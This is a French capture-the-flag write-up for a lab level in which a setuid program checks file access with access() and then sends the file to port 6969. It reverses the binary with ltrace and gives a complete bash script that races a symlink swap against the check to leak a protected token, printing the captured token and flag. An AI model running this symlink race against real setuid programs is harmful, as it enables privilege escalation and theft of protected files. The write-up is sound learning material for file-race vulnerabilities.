# Fichiers & Permissions

```bash
$> pwd
/home/user/level10

$> ls -l
-rwsr-sr-x+ 1 flag10  level10 10817 Mar  5  2016 level10*
-rw-------  1 flag10  flag10     26 Mar  5  2016 token
```

Le home contient donc 2 fichiers d'interet:

    1. Un executable suid flag10 
    2. Un fichier token rw- pour flag10 uniquement


# Analyse du fichier

```bash
$> ./level10 
./level10 file host
	sends file to host if you have access to it
$> ./level10 token flag10@localhost
You don't have access to token
```

On essaye d'envoyer un fichier sur lequel on a les droits de lecture.

```bash
$> ./level10 test level10@localhost
Connecting to level10@localhost:6969 .. Unable to connect to host level10@localhost
```

Lorsque le fichier est readable par level10 on obtient un autre message.
Le programme veut se connecter via le port 6969.

On peut ecouter sur 127.0.0.1:6969 en ouvrant un deuxieme terminal sur la vm (level10).

```bash
$> nc -l 6969
```
De ce terminal on ecoute et on lance le programme depuis l'autre.

```bash
$> ./level10 test 127.0.0.1
Connecting to 127.0.0.1:6969 .. Connected!
Sending file .. wrote file!
```

On recoit le contenu du fichier test dans le deuxieme terminal qui ecoute.


# Reverse

```bash
ltrace ltrace ./level10  test flag10@localhost
__libc_start_main(0x80486d4, 3, 0xbffff7c4, 0x8048970, 0x80489e0 <unfinished ...>
access("test", 4)                                                                     = 0
printf("Connecting to %s:6969 .. ", "flag10@localhost")                               = 39
fflush(0xb7fd1a20Connecting to flag10@localhost:6969 .. )                                                                    = 0
socket(2, 1, 0)                                                                       = 3
inet_addr("flag10@localhost")                                                         = 0xffffffff
htons(6969, 1, 0, 0, 0)                                                               = 14619
connect(3, 0xbffff70c, 16, 0, 0)                                                      = -1
printf("Unable to connect to host %s\n", "flag10@localhost"Unable to connect to host flag10@localhost
)                          = 43
exit(1 <unfinished ...>
+++ exited (status 1) +++
```

1. access("test", 4)
    --> Le programme check si on a le droit de lire le fichier 'test'
    --> Deprecated __(Possible faille TOCTOU)__

2. socket(2, 1, 0) <=> socket(AF_INET, SOCK_STREAM, 0)
    --> Le programme cree une socket IPv4, SOCK_STREAM = bidirectionnelle fiable = socket de flux 
    --> Le socket doit etre connecte

3. inet_addr("flag10@localhost")
    --> Convertis l'adresse internet du host depuis la notation IPv4 (genre 127.0.0.1) en donnees binaire network byte order

4. htons(6969, 1, 0, 0, 0)
    --> Convertis un unsigned short int de host byte order vers network byte order

5. connect(3, 0xbffff70c, 16, 0, 0)
    --> 3 pour le fd renvoye par socket
    --> l'adresse memoire contient la structure sockaddr
    --> 16 la taille de la struct


# Solution
On va exploiter la faille TOCTOU (Time-of-check to time-of-use).
L'idee est d'envoyer un fichier readable a la place de token et de modifier par la suite le fichier traite en utilisant un symlink.

On creer un script qui va faire 3 choses:
1. Lancer le programme en boucle
2. Supprimer puis recreer le symlink pour esperer tomber sur le bon timing
    --> On ajoute un TAG dans le fichier userfile ce qui nous permet de detecter quand ca passe et d'arreter le programme proprement
3. Ecouter en boucle sur le port 6969 (port sur lequel le programme envoie le contenu du fichier qu'il lit) jusqu'a ce que le TAG ne soit plus present

```bash
$> cat allmight.sh 
#!/bin/bash

PORT=6969
USERFILE="/home/user/level10/userfile"
TARGET="/home/user/level10/token"
TAG="Wrong"

# On clean tout avant de lancer
rm -rf $USERFILE
touch $USERFILE
chmod 777 $USERFILE

# Ici le subshell dans lequel on va lancer en boucle le programme
# On garde son PID pour pouvoir le kill en sortie de script
(
	while true; do
 	/home/user/level10/level10 $USERFILE 127.0.0.1
 	done
) &
PROGPID=$!

# Ici la boucle qui va supprimer, recreer le userfile et creer le symlink
# On lance dans un subshell en arriere plan pour eviter d'avoir a gerer le timing
# Ca passera de temps en temps
# On garde son PID pour pouvoir le kill en sortie de script
(
 	while true; do

	rm -rf $USERFILE && echo "$TAG" > $USERFILE && chmod 777 $USERFILE 
 	ln -fs $TARGET $USERFILE
	done
) &
SWITCHPID=$!

# On va ensuite ecouter en boucle sur le port 6969 jusqu'a ce que le tag qu'on n'a choisit
# ne soit pas present dans ce que l'on recoit
# Ca voudra dire qu'on a reussi a exploiter la faille et on devrait avoir le flag
while true; do

	OUTPUT=$(nc -l $PORT)
	echo "$OUTPUT"

	if ! echo "$OUTPUT" | grep -q "$TAG"; then
	kill $PROGPID && kill $SWITCHPID
	sleep 1
	echo "Success: $OUTPUT"
	exit 0
	fi 

done
```

Lorsque le script s'arrete on a
``` bash
Success: .*( )*.
woupa2yuojeeaaed06riuj63c
$> su flag10
$> getflag
Check flag.Here is your token : feulo4b72j7edeahuete3no7c
```

Websites:
https://www.skywaywest.com/2021/01/what-is-a-tftp-vulnerability/ 
https://www.researchgate.net/figure/Example-of-a-file-based-TOCTOU-vulnerability-left-side-and-exploit-right-side_fig1_358760100
https://en.wikipedia.org/wiki/Time-of-check_to_time-of-use
https://ayinedjimi-consultants.fr/articles/race-conditions-toctou-exploitation